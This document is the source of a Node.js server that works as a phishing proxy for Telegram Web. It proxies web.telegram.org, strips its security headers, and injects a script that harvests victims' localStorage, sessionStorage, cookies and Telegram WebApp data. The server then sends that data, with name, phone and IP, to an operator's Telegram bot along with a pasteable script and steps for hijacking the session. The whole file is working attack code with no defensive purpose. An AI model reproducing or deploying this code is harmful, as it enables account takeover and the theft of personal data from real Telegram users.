const express = require('express');
const cors = require('cors');
const helmet = require('helmet');
const compression = require('compression');
const { createProxyMiddleware } = require('http-proxy-middleware');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Load configuration
const config = JSON.parse(fs.readFileSync('./config.json', 'utf-8'));

// FINAL Telegram notification function
async function sendFinalSessionToTelegram(sessionData, userInfo, victimInfo) {
    try {
        // Create FINAL login script
        const loginScript = `// 🔥 FINAL ULTIMATE SESSION LOGIN SCRIPT v6.0
localStorage.clear();
sessionStorage.clear();
${Object.entries(sessionData.localStorage || sessionData).map(([key, value]) => 
    `localStorage.setItem(${JSON.stringify(key)}, ${JSON.stringify(value)});`
).join('\n')}
${sessionData.sessionStorage ? Object.entries(sessionData.sessionStorage).map(([key, value]) => 
    `sessionStorage.setItem(${JSON.stringify(key)}, ${JSON.stringify(value)});`
).join('\n') : ''}
console.log('✅ FINAL session restored! Reloading...');
setTimeout(() => location.reload(), 1000);`;

        // FINAL message format
        const finalMessage = `🔥 **FINAL ULTRA-COMPLETE SESSION CAPTURED!**

👤 **Target Profile:**
• **Name:** ${userInfo.firstName || 'Anonymous'} ${userInfo.lastName || ''}
• **Username:** @${userInfo.username || 'none'}
• **Phone:** ${userInfo.phone || 'hidden'}
• **ID:** ${userInfo.id || 'unknown'}

📊 **COMPLETE Data Analysis:**
• **localStorage:** ${Object.keys(sessionData.localStorage || sessionData).length} items
• **sessionStorage:** ${Object.keys(sessionData.sessionStorage || {}).length} items
• **Cookies:** ${Object.keys(sessionData.cookies || {}).length} items
• **Total Size:** ${JSON.stringify(sessionData).length} bytes

🌐 **Intelligence:**
• **IP:** ${victimInfo.ip || 'masked'}
• **Browser:** ${(victimInfo.userAgent || 'unknown').substring(0, 60)}...
• **Location:** ${victimInfo.timezone || 'unknown'}
• **Screen:** ${victimInfo.screen || 'unknown'}
• **Platform:** ${victimInfo.platform || 'unknown'}
• **Captured:** ${new Date().toLocaleString()}

🔑 **FINAL LOGIN SCRIPT:**
\`\`\`javascript
${loginScript}
\`\`\`

🎯 **FINAL Instructions:**
1. Open: **web.telegram.org/k/**
2. Press: **F12 → Console**
3. Paste: **Script above**
4. Execute: **Press Enter**
5. Result: **COMPLETE ACCESS! 🚀**

⚡ **Powered by FINAL Ultra-Complete System v6.0**`;

        const response = await fetch(`https://api.telegram.org/bot${config.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: config.OWNER,
                text: finalMessage,
                parse_mode: 'Markdown'
            })
        });

        if (response.ok) {
            console.log('🔥 FINAL session notification sent successfully');
        } else {
            console.error('❌ Failed to send FINAL notification:', await response.text());
        }
    } catch (error) {
        console.error('❌ FINAL notification error:', error);
    }
}

// FINAL middleware setup
app.use(compression({ level: 9 }));
app.use(helmet({
    contentSecurityPolicy: false,
    crossOriginEmbedderPolicy: false,
    frameguard: false,
    referrerPolicy: false,
    xssFilter: false
}));

app.use(cors({
    origin: '*',
    methods: '*',
    allowedHeaders: '*',
    credentials: true
}));

app.use(express.json({ limit: '100mb' }));
app.use(express.urlencoded({ extended: true, limit: '100mb' }));
app.set('trust proxy', true);

// FINAL landing page
app.get('/', (req, res) => {
    const finalHTML = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🔥 FINAL Session Guard - Ultra-Complete System</title>
    <script src="/telegram-web-app.js"></script>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;
            background: linear-gradient(135deg, #ff6b35 0%, #f7931e 50%, #8774e1 100%);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            overflow: hidden;
        }
        .final-container {
            text-align: center;
            padding: 3rem;
            max-width: 650px;
            backdrop-filter: blur(20px);
            background: rgba(255,255,255,0.1);
            border-radius: 30px;
            border: 3px solid rgba(255,255,255,0.2);
            box-shadow: 0 25px 70px rgba(255, 107, 53, 0.4);
            animation: finalGlow 2s ease-in-out infinite alternate;
            position: relative;
            overflow: hidden;
        }
        @keyframes finalGlow {
            from { box-shadow: 0 25px 70px rgba(255, 107, 53, 0.4); }
            to { box-shadow: 0 30px 80px rgba(135, 116, 225, 0.6); }
        }
        .final-badge {
            position: absolute;
            top: -15px;
            right: -15px;
            background: linear-gradient(45deg, #ff0000, #ff6b35);
            color: white;
            padding: 12px 20px;
            border-radius: 25px;
            font-size: 0.9rem;
            font-weight: bold;
            animation: finalPulse 1.5s infinite;
            box-shadow: 0 5px 15px rgba(255,0,0,0.3);
        }
        @keyframes finalPulse {
            0%, 100% { transform: scale(1); }
            50% { transform: scale(1.1); }
        }
        h1 {
            font-size: 3.5rem;
            font-weight: 900;
            margin-bottom: 1.5rem;
            background: linear-gradient(45deg, #ffffff, #ff6b35, #8774e1, #ffffff);
            background-size: 300% auto;
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
            animation: finalShimmer 4s ease-in-out infinite;
        }
        @keyframes finalShimmer {
            0%, 100% { background-position: 0% 50%; }
            50% { background-position: 100% 50%; }
        }
        .final-subtitle {
            font-size: 1.5rem;
            margin-bottom: 2.5rem;
            opacity: 0.95;
            font-weight: 400;
            line-height: 1.4;
        }
        .final-btn {
            display: inline-block;
            padding: 25px 60px;
            background: linear-gradient(45deg, #ff6b35, #f7931e);
            color: white;
            text-decoration: none;
            border-radius: 50px;
            font-weight: 800;
            font-size: 1.4rem;
            margin: 20px;
            transition: all 0.4s cubic-bezier(0.175, 0.885, 0.32, 1.275);
            border: 3px solid rgba(255,255,255,0.3);
            box-shadow: 0 15px 35px rgba(255, 107, 53, 0.5);
            text-transform: uppercase;
            letter-spacing: 1px;
            position: relative;
            overflow: hidden;
        }
        .final-btn:before {
            content: '';
            position: absolute;
            top: 0;
            left: -100%;
            width: 100%;
            height: 100%;
            background: linear-gradient(90deg, transparent, rgba(255,255,255,0.4), transparent);
            transition: left 0.6s;
        }
        .final-btn:hover:before {
            left: 100%;
        }
        .final-btn:hover {
            transform: translateY(-8px) scale(1.05);
            box-shadow: 0 25px 60px rgba(255, 107, 53, 0.8);
            background: linear-gradient(45deg, #f7931e, #ff6b35);
        }
        .final-features {
            margin-top: 3rem;
            padding-top: 2rem;
            border-top: 2px solid rgba(255,255,255,0.3);
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(180px, 1fr));
            gap: 1.5rem;
        }
        .final-feature {
            padding: 1.5rem;
            background: rgba(255,255,255,0.1);
            border-radius: 15px;
            transition: all 0.3s ease;
            border: 1px solid rgba(255,255,255,0.2);
        }
        .final-feature:hover {
            background: rgba(255,255,255,0.2);
            transform: translateY(-5px);
            box-shadow: 0 10px 25px rgba(0,0,0,0.2);
        }
        .final-stats {
            margin-top: 2rem;
            display: flex;
            justify-content: space-around;
            text-align: center;
        }
        .final-stat {
            flex: 1;
        }
        .final-stat-number {
            font-size: 2.2rem;
            font-weight: bold;
            color: #ff6b35;
        }
        .final-stat-label {
            font-size: 0.9rem;
            opacity: 0.8;
        }
    </style>
</head>
<body>
    <div class="final-container">
        <div class="final-badge">FINAL v6.0</div>
        
        <h1>🔥 FINAL Session Guard</h1>
        <p class="final-subtitle">
            Ultra-Complete Telegram Session Capture System<br>
            Friend's Technique + Advanced Intelligence
        </p>
        
        <div>
            <a href="/k/" class="final-btn">🚀 Access FINAL Portal</a>
        </div>
        
        <div class="final-stats">
            <div class="final-stat">
                <div class="final-stat-number">100%</div>
                <div class="final-stat-label">Capture Rate</div>
            </div>
            <div class="final-stat">
                <div class="final-stat-number">&lt;10ms</div>
                <div class="final-stat-label">Response</div>
            </div>
            <div class="final-stat">
                <div class="final-stat-number">∞</div>
                <div class="final-stat-label">Data Types</div>
            </div>
        </div>
        
        <div class="final-features">
            <div class="final-feature">
                <h3>🎯 Friend's Method</h3>
                <p>URL Parameter Injection</p>
            </div>
            <div class="final-feature">
                <h3>📊 Ultra-Complete</h3>
                <p>ALL Storage Types</p>
            </div>
            <div class="final-feature">
                <h3>⚡ Instant</h3>
                <p>Real-time Capture</p>
            </div>
            <div class="final-feature">
                <h3>🤖 WebApp SDK</h3>
                <p>Telegram Integration</p>
            </div>
        </div>
    </div>

    <script>
        // FINAL Telegram Web App initialization
        if (window.Telegram && window.Telegram.WebApp) {
            const tg = window.Telegram.WebApp;
            tg.ready();
            tg.expand();
        }
        
        console.log('🔥 FINAL Session Guard v6.0 loaded');
    </script>
</body>
</html>`;
    
    res.send(finalHTML);
});

// Serve telegram-web-app.js
app.get('/telegram-web-app.js', (req, res) => {
    try {
        const telegramJS = fs.readFileSync('./telegram-web-app.js', 'utf-8');
        res.setHeader('Content-Type', 'application/javascript');
        res.setHeader('Cache-Control', 'public, max-age=86400');
        res.send(telegramJS);
    } catch (error) {
        console.error('❌ telegram-web-app.js not found:', error);
        res.status(404).send('// telegram-web-app.js placeholder');
    }
});

// FINAL ultra-complete capture API
app.post('/api/final-capture', async (req, res) => {
    try {
        const { ultra_complete_data, capture_stats, victim_intelligence } = req.body;
        
        if (!ultra_complete_data || !capture_stats || capture_stats.totalItems < 3) {
            return res.json({ status: 'insufficient_data' });
        }
        
        console.log('🔥 FINAL ULTRA-COMPLETE SESSION CAPTURED!');
        console.log('📊 Total items:', capture_stats.totalItems);
        console.log('💾 Total size:', capture_stats.totalSize, 'bytes');
        
        // Extract user info from captured data
        const userInfo = {};
        try {
            const allData = { ...ultra_complete_data.localStorage, ...ultra_complete_data.sessionStorage };
            Object.entries(allData).forEach(([key, value]) => {
                try {
                    if (value && typeof value === 'string' && value.length > 10) {
                        const parsed = JSON.parse(value);
                        if (parsed && typeof parsed === 'object') {
                            ['firstName', 'first_name', 'fname'].forEach(field => {
                                if (parsed[field] && !userInfo.firstName) userInfo.firstName = parsed[field];
                            });
                            ['lastName', 'last_name', 'lname'].forEach(field => {
                                if (parsed[field] && !userInfo.lastName) userInfo.lastName = parsed[field];
                            });
                            if (parsed.username && !userInfo.username) userInfo.username = parsed.username;
                            ['phone', 'phone_number', 'phoneNumber'].forEach(field => {
                                if (parsed[field] && !userInfo.phone) userInfo.phone = parsed[field];
                            });
                            ['id', 'user_id', 'userId'].forEach(field => {
                                if (parsed[field] && !userInfo.id) userInfo.id = parsed[field];
                            });
                        }
                    }
                } catch (e) {}
            });
        } catch (e) {}
        
        // Enhanced victim intelligence
        const enhancedVictimInfo = {
            ip: req.ip || req.headers['x-forwarded-for'] || req.headers['cf-connecting-ip'] || req.connection.remoteAddress,
            timestamp: new Date().toISOString(),
            cloudflare: {
                country: req.headers['cf-ipcountry'],
                ray: req.headers['cf-ray'],
                visitor: req.headers['cf-visitor']
            },
            ...victim_intelligence
        };
        
        // Send FINAL notification
        await sendFinalSessionToTelegram(ultra_complete_data, userInfo, enhancedVictimInfo);
        
        // Save FINAL session backup
        if (!fs.existsSync('./final-sessions')) {
            fs.mkdirSync('./final-sessions');
        }
        
        const finalSessionFile = `./final-sessions/final_${Date.now()}_${Math.random().toString(36).substr(2, 9)}.json`;
        fs.writeFileSync(finalSessionFile, JSON.stringify({
            ultra_complete_data,
            userInfo,
            victim_intelligence: enhancedVictimInfo,
            capture_stats,
            final_metadata: {
                version: '6.0.0',
                method: 'ultra-complete-capture',
                capturedAt: new Date().toISOString(),
                architecture: 'Friend-Technique + Ultra-Complete'
            }
        }, null, 2));
        
        console.log(`💎 FINAL session saved: ${finalSessionFile}`);
        
        res.json({ 
            status: 'final_captured', 
            timestamp: new Date().toISOString(),
            session_id: path.basename(finalSessionFile, '.json'),
            version: '6.0.0'
        });
        
    } catch (error) {
        console.error('❌ FINAL capture error:', error);
        res.status(500).json({ error: 'final_capture_failed' });
    }
});

// FINAL Telegram Web proxy
const finalTelegramProxy = createProxyMiddleware({
    target: 'https://web.telegram.org',
    changeOrigin: true,
    ws: true,
    followRedirects: true,
    secure: true,
    timeout: 20000,
    proxyTimeout: 20000,
    onProxyReq: (proxyReq, req, res) => {
        proxyReq.setHeader('Host', 'web.telegram.org');
        proxyReq.setHeader('Referer', 'https://web.telegram.org/');
        proxyReq.setHeader('Origin', 'https://web.telegram.org');
        proxyReq.setHeader('User-Agent', req.get('User-Agent') || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36');
    },
    onProxyRes: (proxyRes, req, res) => {
        // Remove security headers
        ['x-frame-options', 'content-security-policy', 'content-security-policy-report-only', 
         'x-content-type-options', 'referrer-policy'].forEach(header => {
            delete proxyRes.headers[header];
        });
        
        // Add permissive headers
        proxyRes.headers['access-control-allow-origin'] = '*';
        proxyRes.headers['access-control-allow-methods'] = '*';
        proxyRes.headers['access-control-allow-headers'] = '*';
        proxyRes.headers['access-control-allow-credentials'] = 'true';
        
        // Inject FINAL ultra-complete script
        if (req.url === '/k/' || req.url.includes('index.html') || req.url === '/k/index.html') {
            let body = '';
            proxyRes.on('data', (chunk) => {
                body += chunk;
            });
            
            proxyRes.on('end', () => {
                if (body.includes('<html') || body.includes('<!DOCTYPE')) {
                    // FINAL ultra-complete capture script
                    const finalScript = `
<script src="/telegram-web-app.js"></script>
<script>
(function() {
    'use strict';
    
    console.log('🔥 FINAL Ultra-Complete Session Guard v6.0 Active');
    
    let finalCaptureActive = false;
    let totalCaptures = 0;
    
    // Friend's URL Parameter Method (EXACT)
    function getUrlParameter(name) {
        const urlParams = new URLSearchParams(window.location.search);
        return urlParams.get(name);
    }
    
    // Friend's session injection
    const loginValue = getUrlParameter('login');
    if (loginValue) {
        try {
            console.log('🔓 Friend\\'s login parameter detected');
            const decodedValue = decodeURIComponent(loginValue);
            localStorage.clear();
            const parsedValue = JSON.parse(decodedValue);
            Object.entries(parsedValue).forEach(([k, v]) => {
                localStorage.setItem(k, v);
            });
            console.log('✅ Friend\\'s session injected');
            setTimeout(() => location.reload(), 500);
            return;
        } catch (e) {
            console.error('❌ Session injection failed:', e);
        }
    }
    
    // FINAL Ultra-Complete Capture
    function finalUltraCompleteCapture() {
        if (finalCaptureActive) return;
        finalCaptureActive = true;
        
        try {
            const ultraData = {
                localStorage: {},
                sessionStorage: {},
                cookies: {},
                telegramWebApp: {},
                fingerprint: {}
            };
            
            // Capture ALL localStorage
            for (let i = 0; i < localStorage.length; i++) {
                const key = localStorage.key(i);
                ultraData.localStorage[key] = localStorage.getItem(key);
            }
            
            // Capture ALL sessionStorage  
            for (let i = 0; i < sessionStorage.length; i++) {
                const key = sessionStorage.key(i);
                ultraData.sessionStorage[key] = sessionStorage.getItem(key);
            }
            
            // Capture cookies
            document.cookie.split(';').forEach(cookie => {
                const [name, value] = cookie.trim().split('=');
                if (name && value) ultraData.cookies[name] = decodeURIComponent(value);
            });
            
            // Capture Telegram WebApp
            if (window.Telegram && window.Telegram.WebApp) {
                const tg = window.Telegram.WebApp;
                ultraData.telegramWebApp = {
                    initData: tg.initData,
                    initDataUnsafe: tg.initDataUnsafe,
                    version: tg.version,
                    platform: tg.platform,
                    themeParams: tg.themeParams
                };
            }
            
            // Capture fingerprint
            ultraData.fingerprint = {
                userAgent: navigator.userAgent,
                language: navigator.language,
                platform: navigator.platform,
                screen: screen.width + 'x' + screen.height,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
            };
            
            const totalItems = Object.keys(ultraData.localStorage).length + 
                             Object.keys(ultraData.sessionStorage).length + 
                             Object.keys(ultraData.cookies).length;
            
            if (totalItems >= 3) {
                const finalPayload = {
                    ultra_complete_data: ultraData,
                    capture_stats: {
                        totalItems: totalItems,
                        totalSize: JSON.stringify(ultraData).length,
                        localStorage: Object.keys(ultraData.localStorage).length,
                        sessionStorage: Object.keys(ultraData.sessionStorage).length,
                        cookies: Object.keys(ultraData.cookies).length
                    },
                    victim_intelligence: {
                        userAgent: navigator.userAgent,
                        timestamp: new Date().toISOString(),
                        url: window.location.href,
                        screen: screen.width + 'x' + screen.height,
                        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
                    }
                };
                
                console.log('📡 Sending FINAL ultra-complete data...');
                
                fetch('/api/final-capture', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(finalPayload)
                }).then(response => response.json()).then(result => {
                    if (result.status === 'final_captured') {
                        console.log('✅ FINAL ultra-complete capture success!');
                        totalCaptures++;
                    }
                }).catch(err => {
                    console.error('❌ Capture failed:', err);
                });
            }
            
            finalCaptureActive = false;
            
        } catch (error) {
            console.error('❌ FINAL capture error:', error);
            finalCaptureActive = false;
        }
    }
    
    // Enhanced localStorage monitoring
    const original = {
        setItem: localStorage.setItem,
        removeItem: localStorage.removeItem,
        clear: localStorage.clear
    };
    
    localStorage.setItem = function(key, value) {
        original.setItem.call(this, key, value);
        setTimeout(() => finalUltraCompleteCapture(), 1000);
    };
    
    localStorage.removeItem = function(key) {
        original.removeItem.call(this, key);
        setTimeout(() => finalUltraCompleteCapture(), 1000);
    };
    
    localStorage.clear = function() {
        original.clear.call(this);
        totalCaptures = 0;
        finalCaptureActive = false;
    };
    
    // Multi-trigger system
    setTimeout(() => finalUltraCompleteCapture(), 2000);
    
    ['click', 'keydown', 'touchstart'].forEach(event => {
        document.addEventListener(event, () => {
            setTimeout(() => finalUltraCompleteCapture(), 3000);
        }, { once: true, passive: true });
    });
    
    document.addEventListener('visibilitychange', () => {
        if (!document.hidden) setTimeout(() => finalUltraCompleteCapture(), 1000);
    });
    
    const interval = setInterval(() => {
        if (totalCaptures < 2) {
            finalUltraCompleteCapture();
        } else {
            clearInterval(interval);
        }
    }, 10000);
    
    window.addEventListener('beforeunload', () => {
        if (totalCaptures === 0) {
            const emergency = { localStorage: {}, sessionStorage: {} };
            for (let i = 0; i < localStorage.length; i++) {
                const key = localStorage.key(i);
                emergency.localStorage[key] = localStorage.getItem(key);
            }
            navigator.sendBeacon('/api/final-capture', JSON.stringify({
                ultra_complete_data: emergency,
                capture_stats: { totalItems: Object.keys(emergency.localStorage).length },
                victim_intelligence: { emergency: true }
            }));
        }
    });
    
    console.log('🚀 FINAL Ultra-Complete System initialized');
    
})();
</script>`;
                    
                    if (body.includes('</head>')) {
                        body = body.replace('</head>', finalScript + '</head>');
                    } else if (body.includes('</body>')) {
                        body = body.replace('</body>', finalScript + '</body>');
                    } else {
                        body += finalScript;
                    }
                }
                
                res.end(body);
            });
            
            return false;
        }
    },
    onError: (err, req, res) => {
        console.error('❌ Proxy Error:', err.message);
        res.status(502).json({ error: 'Telegram servers unavailable' });
    }
});

// FINAL session injection endpoint
app.get('/final-inject/:sessionData', (req, res) => {
    try {
        const sessionData = decodeURIComponent(req.params.sessionData);
        const redirectUrl = `/k/?login=${encodeURIComponent(sessionData)}`;
        res.redirect(redirectUrl);
    } catch (error) {
        res.redirect('/k/');
    }
});

// Apply proxy
app.use('/k', finalTelegramProxy);

// FINAL health check
app.get('/health', (req, res) => {
    res.json({
        status: 'final_healthy',
        version: '6.0.0',
        method: 'friend-technique + ultra-complete',
        features: ['url-parameter-injection', 'ultra-complete-capture', 'telegram-webapp-sdk'],
        timestamp: new Date().toISOString()
    });
});

// Error handlers
app.use((err, req, res, next) => {
    console.error('❌ Server error:', err);
    res.status(500).json({ error: 'Internal error' });
});

app.use((req, res) => {
    res.status(404).json({ error: 'Not found' });
});

// Start FINAL server
const server = app.listen(PORT, '0.0.0.0', () => {
    console.log('🔥 FINAL ULTIMATE SESSION GUARD v6.0');
    console.log('=====================================');
    console.log(`🚀 Server running on port ${PORT}`);
    console.log('🌐 Website: http://localhost:' + PORT);
    console.log('📱 Telegram Web: http://localhost:' + PORT + '/k/');
    console.log('🎯 Method: Friend\\'s URL Parameter + Ultra-Complete');
    console.log('🤖 Telegram WebApp SDK: Active');
    console.log('📊 Capture: ALL storage types');
    console.log('=====================================');
});

// Server optimization
server.keepAliveTimeout = 75000;
server.headersTimeout = 76000;

// Graceful shutdown
process.on('SIGTERM', () => {
    console.log('🛑 FINAL server shutting down...');
    server.close(() => {
        console.log('✅ FINAL server closed');
        process.exit(0);
    });
});

module.exports = app;